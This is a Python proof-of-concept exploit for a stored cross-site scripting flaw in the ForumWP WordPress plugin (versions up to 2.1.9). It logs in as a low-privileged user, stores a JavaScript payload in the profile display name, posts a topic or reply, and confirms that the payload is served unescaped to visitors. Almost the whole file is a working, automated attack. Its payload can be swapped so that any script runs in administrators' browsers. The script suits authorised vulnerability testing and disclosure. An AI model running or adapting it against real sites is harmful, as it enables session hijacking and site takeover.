#!/usr/bin/env python3
"""
ForumWP <= 2.1.9 - Stored XSS via User Display Name
====================================================

A low-privileged ForumWP user (Participant/Subscriber) can store a malicious
display name via the front-end "Edit Profile" form. The value is later rendered
without escaping into HTML attributes and Underscore JS templates, so a victim
who opens a ForumWP page executes arbitrary JavaScript.

This script automates the attacker side:
  1. logs in to WordPress as the low-privileged user,
  2. updates the profile display name with the XSS payload,
  3. optionally creates a topic (forum URL) or a reply (topic URL),
  4. verifies that the payload is returned raw by the public AJAX endpoint.

Usage examples
--------------
  python3 poc.py --url=http://localhost/wordpress/forum/test-forum/
  python3 poc.py --url=http://localhost/wordpress/topic/xss-test-topic/
  python3 poc.py --url=http://localhost/wordpress/topics/

Default credentials are attacker:attackerpass (change with --username/--password,
or pass an existing session with --cookie).

Only use this against systems you are authorised to test.
"""

import argparse
import json
import re
import sys
import textwrap
from urllib.parse import urlparse

try:
    import requests
    from bs4 import BeautifulSoup
except ImportError:
    sys.stderr.write(
        "[-] Missing dependencies. Install them with:\n"
        "    python3 -m pip install requests beautifulsoup4\n"
    )
    sys.exit(1)


DEFAULT_PAYLOAD = '" onload="alert(document.domain)//'
DEFAULT_USERNAME = "attacker"
DEFAULT_PASSWORD = "attackerpass"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125 Safari/537.36"


class PoCError(Exception):
    pass


def log(msg=""):
    print(msg, flush=True)


def make_session(insecure=False):
    s = requests.Session()
    s.headers.update({"User-Agent": UA})
    s.verify = not insecure
    return s


def apply_cookie_string(session, base, cookie_string):
    host = urlparse(base).hostname
    for part in cookie_string.split(";"):
        if "=" not in part:
            continue
        name, value = part.split("=", 1)
        session.cookies.set(name.strip(), value.strip(), domain=host)


def discover_base(session, url):
    """Find the WordPress site root (e.g. http://host/wordpress) from any page."""
    try:
        r = session.get(url, timeout=30)
    except requests.RequestException as exc:
        raise PoCError(f"Cannot reach {url}: {exc}") from exc

    html = r.text or ""
    # WordPress advertises its REST root on nearly every front-end page.
    for pattern in (
        r'<link[^>]+rel=["\']https://api\.w\.org/["\'][^>]+href=["\']([^"\']+)',
        r'<link[^>]+href=["\']([^"\']+/wp-json/?)[^"\']*["\'][^>]+rel=["\']https://api\.w\.org/',
    ):
        m = re.search(pattern, html, re.I)
        if m:
            rest = m.group(1)
            base = rest.split("/wp-json", 1)[0]
            if base:
                return base.rstrip("/")

    parsed = urlparse(r.url)
    path = parsed.path or "/"
    for marker in (
        "/forum/",
        "/topic/",
        "/topics/",
        "/forums/",
        "/profile/",
        "/wp-admin",
        "/wp-login",
        "/wp-content",
    ):
        idx = path.find(marker)
        if idx != -1:
            path = path[:idx]
            break
    else:
        path = ""

    return f"{parsed.scheme}://{parsed.netloc}{path.rstrip('/')}"


def login(session, base, username, password):
    login_url = f"{base}/wp-login.php"
    session.get(login_url, timeout=30)
    data = {
        "log": username,
        "pwd": password,
        "rememberme": "forever",
        "wp-submit": "Log In",
        "redirect_to": f"{base}/wp-admin/",
        "testcookie": "1",
    }
    r = session.post(login_url, data=data, allow_redirects=True, timeout=30)
    logged_in = any(name.startswith("wordpress_logged_in") for name in session.cookies.keys())
    if not logged_in:
        if "login_error" in r.text or "incorrect" in r.text.lower():
            raise PoCError(f"Login failed for user '{username}' (bad credentials?)")
        raise PoCError("Login failed: WordPress did not set an authenticated cookie")
    log(f"[+] Logged in as '{username}'")


def profile_edit_url(session, base):
    r = session.get(f"{base}/profile/", allow_redirects=True, timeout=30)
    if "/profile/" not in urlparse(r.url).path:
        raise PoCError(
            "Could not resolve the ForumWP profile page. "
            "Make sure the ForumWP profile page exists and permalinks are enabled."
        )
    return r.url.rstrip("/") + "/edit/"


def set_display_name(session, base, payload, email_override=None):
    edit_url = profile_edit_url(session, base)
    r = session.get(edit_url, timeout=30)
    soup = BeautifulSoup(r.text, "html.parser")

    form = None
    for candidate in soup.find_all("form"):
        if (
            candidate.find("input", {"name": "user_email"})
            and candidate.find("input", {"name": "nonce"})
            and candidate.find("input", {"name": "fmwp-action", "value": "edit-profile"})
        ):
            form = candidate
            break
    if form is None:
        raise PoCError("Could not find the ForumWP edit-profile form (nonce missing?)")

    data = {}
    for inp in form.find_all("input"):
        name = inp.get("name")
        if not name:
            continue
        typ = (inp.get("type") or "text").lower()
        if typ in ("submit", "button", "reset", "file"):
            continue
        if typ in ("checkbox", "radio") and not inp.has_attr("checked"):
            continue
        data[name] = inp.get("value", "")

    for ta in form.find_all("textarea"):
        if ta.get("name"):
            data[ta["name"]] = ta.text or ""

    data["first_name"] = payload
    data["last_name"] = ""
    if email_override:
        data["user_email"] = email_override
    data["update"] = "Update"

    r = session.post(
        edit_url,
        data=data,
        headers={"Referer": edit_url},
        allow_redirects=True,
        timeout=30,
    )
    lowered = (r.text or "").lower()
    for err in ("security issue", "empty email", "invalid email", "email already exists", "invalid user url"):
        if err in lowered:
            raise PoCError(f"Profile update rejected by ForumWP: {err}")

    # The value attribute is HTML-decoded by BeautifulSoup, so compare the raw payload.
    r = session.get(edit_url, timeout=30)
    check = BeautifulSoup(r.text, "html.parser").find("input", {"name": "first_name"})
    stored = check.get("value", "") if check else ""
    if stored != payload:
        raise PoCError(
            "Profile update did not persist the payload. "
            f"Stored first_name was: {stored!r}"
        )
    log(f"[+] Display name payload stored via {edit_url}")
    return edit_url


def extract_front_nonce(html):
    # fmwp_front_data is a large JSON object (allowed_html), so pull the nonce
    # directly instead of trying to parse the whole blob.
    m = re.search(r'fmwp_front_data\s*=\s*\{.*?"nonce"\s*:\s*"([^"]+)"', html, re.S)
    return m.group(1) if m else ""


def parse_popup(html, wrapper_id):
    soup = BeautifulSoup(html, "html.parser")
    wrapper = soup.find(id=wrapper_id)
    if wrapper is None:
        return None
    form = wrapper.find("form")
    return form or wrapper


def form_value(form, name):
    inp = form.find("input", {"name": name}) if form else None
    return inp.get("value", "") if inp else ""


def create_topic(session, base, forum_url):
    r = session.get(forum_url, timeout=30)
    form = parse_popup(r.text, "fmwp-topic-popup-wrapper")
    if form is None:
        raise PoCError("Could not find the topic form on the given forum URL")

    nonce = form_value(form, "nonce")
    forum_id = form_value(form, "fmwp-topic[forum_id]")
    if not forum_id:
        m = re.search(r'data-fmwp_forum_id=["\'](\d+)["\']', r.text)
        forum_id = m.group(1) if m else ""
    if not nonce or not forum_id:
        raise PoCError("Could not extract topic nonce/forum id (is this a ForumWP forum page?)")

    title = "Stored XSS PoC"
    data = {
        "action": "fmwp_create_topic",
        "fmwp-action": "create-topic",
        "fmwp-topic[topic_id]": "",
        "fmwp-topic[forum_id]": forum_id,
        "fmwp-topic[title]": title,
        "fmwp-topic[content]": "ForumWP stored XSS PoC content.",
        "nonce": nonce,
    }
    r = session.post(
        f"{base}/wp-admin/admin-ajax.php",
        data=data,
        headers={"X-Requested-With": "XMLHttpRequest", "Referer": forum_url},
        timeout=30,
    )
    try:
        payload = r.json()
    except ValueError:
        raise PoCError(f"Unexpected topic response: {r.text[:300]}")
    if not payload.get("success"):
        raise PoCError(f"Topic creation failed: {payload}")

    permalink = (payload.get("data") or {}).get("permalink", "")
    log(f"[+] Created topic: {permalink or title}")
    return permalink


def create_reply(session, base, topic_url):
    r = session.get(topic_url, timeout=30)
    form = parse_popup(r.text, "fmwp-reply-popup-wrapper")
    if form is None:
        raise PoCError("Could not find the reply form on the given topic URL")

    nonce = form_value(form, "nonce")
    topic_id = form_value(form, "fmwp-reply[topic_id]")
    if not nonce or not topic_id:
        raise PoCError("Could not extract reply nonce/topic id (is this a ForumWP topic page?)")

    data = {
        "action": "fmwp_create_reply",
        "fmwp-action": "create-reply",
        "fmwp-reply[reply_id]": "",
        "fmwp-reply[topic_id]": topic_id,
        "fmwp-reply[parent_id]": "",
        "fmwp-reply[content]": "ForumWP stored XSS PoC reply.",
        "nonce": nonce,
    }
    r = session.post(
        f"{base}/wp-admin/admin-ajax.php",
        data=data,
        headers={"X-Requested-With": "XMLHttpRequest", "Referer": topic_url},
        timeout=30,
    )
    try:
        payload = r.json()
    except ValueError:
        raise PoCError(f"Unexpected reply response: {r.text[:300]}")
    if not payload.get("success"):
        raise PoCError(f"Reply creation failed: {payload}")

    created = payload.get("data") or {}
    log(f"[+] Created reply on topic {topic_id}")
    return created.get("permalink", topic_url)


def verify_as_victim(base, payload, insecure=False):
    """Open /topics/ as a fresh (unauthenticated) visitor and ask the public AJAX
    endpoint for topics. A vulnerable server returns the raw payload in 'author'."""
    victim = make_session(insecure=insecure)
    r = victim.get(f"{base}/topics/", timeout=30)
    nonce = extract_front_nonce(r.text)
    if not nonce:
        log("[?] Could not extract fmwp front-end nonce; skipping AJAX verification")
        return None

    r = victim.post(
        f"{base}/wp-admin/admin-ajax.php",
        data={"action": "fmwp_get_topics", "page": 1, "order": "date_desc", "nonce": nonce},
        headers={"X-Requested-With": "XMLHttpRequest", "Referer": f"{base}/topics/"},
        timeout=30,
    )
    body = r.text or ""
    try:
        parsed = r.json()
    except ValueError:
        parsed = None

    if parsed is not None:
        for topic in (parsed.get("data") or []):
            author = topic.get("author", "")
            if author == payload or payload in author:
                log("[+] Verification: payload is returned unescaped by fmwp_get_topics")
                log(f"[+] Vulnerable topic: {topic.get('permalink')} (author={author!r})")
                return True
        log("[-] Verification: payload was not found in the fmwp_get_topics response")
        return False

    # Fallback for a non-JSON response: undo JSON escaping before matching.
    normalized = body.replace("\\/", "/").replace('\\"', '"')
    if payload in normalized:
        log("[+] Verification: payload is returned unescaped by fmwp_get_topics")
        return True

    log("[-] Verification: payload was not found raw in fmwp_get_topics response")
    return False


def main():
    parser = argparse.ArgumentParser(
        description="Automated PoC for ForumWP <= 2.1.9 stored XSS via user display name.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent(
            """\
            Examples:
              python3 poc.py --url=http://localhost/wordpress/forum/test-forum/
              python3 poc.py --url=http://localhost/wordpress/topic/xss-test-topic/
              python3 poc.py --url=http://localhost/wordpress/topics/ --no-create
            """
        ),
    )
    parser.add_argument("--url", required=True, help="Any ForumWP page URL (forum, topic or topics list)")
    parser.add_argument("--username", default=DEFAULT_USERNAME, help="Low-privileged username (default: attacker)")
    parser.add_argument("--password", default=DEFAULT_PASSWORD, help="Password (default: attackerpass)")
    parser.add_argument("--cookie", default="", help="Reuse an authenticated Cookie header instead of logging in")
    parser.add_argument("--payload", default=DEFAULT_PAYLOAD, help="XSS payload for first_name")
    parser.add_argument("--email", default="", help="Optional new email for the profile")
    parser.add_argument("--no-create", action="store_true", help="Only update the display name (do not create topic/reply)")
    parser.add_argument("--insecure", action="store_true", help="Disable TLS certificate verification")
    args = parser.parse_args()

    log("[*] ForumWP <= 2.1.9 stored XSS PoC")
    log(f"[*] Target : {args.url}")
    log(f"[*] Payload: {args.payload}")

    try:
        session = make_session(insecure=args.insecure)
        base = discover_base(session, args.url)
        log(f"[+] WordPress base: {base}")

        if args.cookie:
            apply_cookie_string(session, base, args.cookie)
            log("[+] Reusing supplied session cookie")
        else:
            login(session, base, args.username, args.password)

        set_display_name(session, base, args.payload, email_override=args.email)

        path = urlparse(args.url).path
        trigger_urls = [f"{base}/topics/", args.url]
        created_url = ""
        if not args.no_create:
            if re.search(r"/forum/[^/]+/?$", path):
                created_url = create_topic(session, base, args.url)
            elif re.search(r"/topic/[^/]+/?$", path):
                created_url = create_reply(session, base, args.url)
            else:
                log("[*] URL is not a forum/topic page; skipping content creation")

        if created_url:
            trigger_urls.insert(0, created_url)

        verified = verify_as_victim(base, args.payload, insecure=args.insecure)

        log("\n===== RESULT =====")
        log(f"Stored display name : {args.payload}")
        log("Victim trigger URL(s):")
        for url in dict.fromkeys(trigger_urls):
            log(f"  - {url}")
        if verified:
            log("Status              : VULNERABLE (verified unescaped output)")
        elif verified is False:
            log("Status              : profile updated, but AJAX verification did not find the payload")
            log("                      Open the trigger URL in a browser as a victim to confirm.")
        else:
            log("Status              : profile updated (verification skipped)")
        log("\nOpen one of the trigger URLs as an administrator/victim in a browser.")
        log("The 'onload' payload executes automatically through the topic-list avatar.")
        return 0 if verified is not False else 2
    except PoCError as exc:
        sys.stderr.write(f"[-] {exc}\n")
        return 1
    except requests.RequestException as exc:
        sys.stderr.write(f"[-] HTTP error: {exc}\n")
        return 1


if __name__ == "__main__":
    sys.exit(main())
